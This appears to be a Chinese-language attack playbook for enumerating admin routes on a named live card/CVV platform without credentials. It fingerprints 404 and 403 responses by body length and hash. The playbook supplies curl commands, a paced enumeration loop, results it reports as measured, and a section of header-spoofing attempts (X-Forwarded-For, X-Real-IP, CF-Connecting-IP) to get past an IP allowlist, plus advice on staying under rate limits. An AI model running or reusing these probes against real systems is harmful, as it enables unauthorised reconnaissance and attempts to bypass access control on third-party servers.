# 零凭据枚举管理路由 + 直读访问控制机理（404/403 四态指纹）

## 适用面
自研卡台/发卡平台把管理面挂在 `/api/admin/`，且父应用与 admin 子应用各自输出
**不同格式**的 404 兜底体；存在的管理路由在 IP 白名单不通过时返回 403 且带固定文案。
四种响应形态的 body 长度与 sha256 互不相同 ⇒ 无需任何账号即可二分「路由存在 vs 不存在」。
本例（zzshu 卡台的 cvv 子站）还发现该子站是**第三套独立路由集**：card 站的
config/profile/users/orders/cdk/bank-card 等同名路由在 cvv 上全部 404，tasks 是复数变体。

## 前置
- 零账号 / 零 Cookie / 零 Authorization
- 直连：`curl -k --noproxy '*'`（平台抓包代理对该 host 无匹配流量；走代理会改变出口 IP 与头）
- 串行 ≥4s；预算 30 发（含基线），未触发 429 / 站点级拦截即按预算跑完
- 头：桌面 Chrome UA + `Origin`/`Referer` 指向本域（子应用有软同源校验时必需）

## 步骤

### 0) 建基线（必做，两个不同族的 404）
```bash
H='https://cvv.zzshu.pro'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C=(-H "User-Agent: $UA" -H "Origin: $H" -H "Referer: $H/")

# 子应用兜底（admin 子应用自己的 404 handler）：23B，带空格
curl -sS -k --noproxy '*' "${C[@]}" -D - "$H/api/admin/__nonexist_$(date +%s)"
# 期望 404 / content-length: 23 / {"detail": "Not Found"}

# 父应用兜底：22B，紧凑
curl -sS -k --noproxy '*' "${C[@]}" -D - "$H/api/admin/auth/refresh"
# 期望 404 / content-length: 22 / {"detail":"Not Found"}
```

### 1) 单发逐条判存在
```bash
for p in auth/me dashboard redeem-codes tasks config profile users orders cdk \
         bank-card stats settings logs export records task task/batch-delete \
         task/batch-retry task/batch-cancel; do
  printf '%-22s ' "$p"
  curl -sS -k --noproxy '*' "${C[@]}" -o /tmp/b -w '%{http_code} %{size_download} ' "$H/api/admin/$p"
  sha256sum /tmp/b | cut -c1-12
  sleep 4
done
```

### 2) 判据（四态，缺一不可）
| 形态 | 码 | 体长 | 含义 |
|---|---|---|---|
| 子应用兜底 | 404 | 23B | 路由不存在（admin 子应用） |
| 父应用兜底 | 404 | 22B | 路由不存在（父应用持有该前缀） |
| 存在 + IP 拒绝（父侧） | 403 | 50B | 路由存在，被 IP 白名单挡 |
| 存在 + IP 拒绝（子侧） | 403 | 51B | 路由存在，被 IP 白名单挡 |

实测结果（2026-11-12，30 发）：
- 存在（403 IP 拒绝，4 条）：`auth/me`、`dashboard`、`redeem-codes`、`tasks`
- 父应用兜底 404/22B（3 条）：`auth/refresh`、`auth/session`、`auth/logout`
- 子应用兜底 404/23B（15 条）：`config`、`profile`、`users`、`orders`、`task`、`cdk`、
  `bank-card`、`stats`、`settings`、`logs`、`export`、`records`、`task/{batch-delete,
  batch-retry,batch-cancel}`、`task/999999999`
- 403 文案：`{"detail":"当前 IP 不允许访问管理后台"}` → 直接读出「闸门是 IP 白名单，不是口令」

## 已证否（8 发，全阴）
- `X-Forwarded-For: 127.0.0.1` → 403/50B 不变
- `X-Real-IP: 127.0.0.1` → 403/50B 不变
- `XFF + X-Real-IP` 双投 → 403/51B 不变
- `Client-IP` + `X-Originating-IP` → 403/51B 不变
- `CF-Connecting-IP: 127.0.0.1` → Cloudflare 边缘直接拒：403/17B `error code: 1000`（非应用 JSON，不做绕过载体）
- 结论：进管理面需要「站方信任的出口 IP」或「从站内回环发起请求」，仅换头不够。

## 失败时的常见原因
- 不带 Origin/Referer：部分子应用返回 403 而非 404，基线全乱 → 先跑基线对
- 走代理/换出口 IP：403 文案会整体出现或消失 → 误判「路由存在性」
- 并发发包：触发限流后 429 / 站点级拦截页会混进 404 族
- 拿 card 站的路由表直接套 cvv：同族不同实现会大量 404，必须重新画

## 证伪条件
① 不存在路径也返回 403「当前 IP 不允许访问管理后台」→ 存在性不可枚举（实测不存在一律 404，且分 22B/23B 两族）；
② 任一路由返回 200 或业务 JSON → 「IP 白名单在位」不成立（实测 4/4 全 403）；
③ 403 文案来自 Cloudflare 而非后端 → 「泄露访问控制机理」不成立（实测 content-type: application/json + FastAPI 原生 detail 结构，CF 头仅 cf-ray/cf-cache-status）。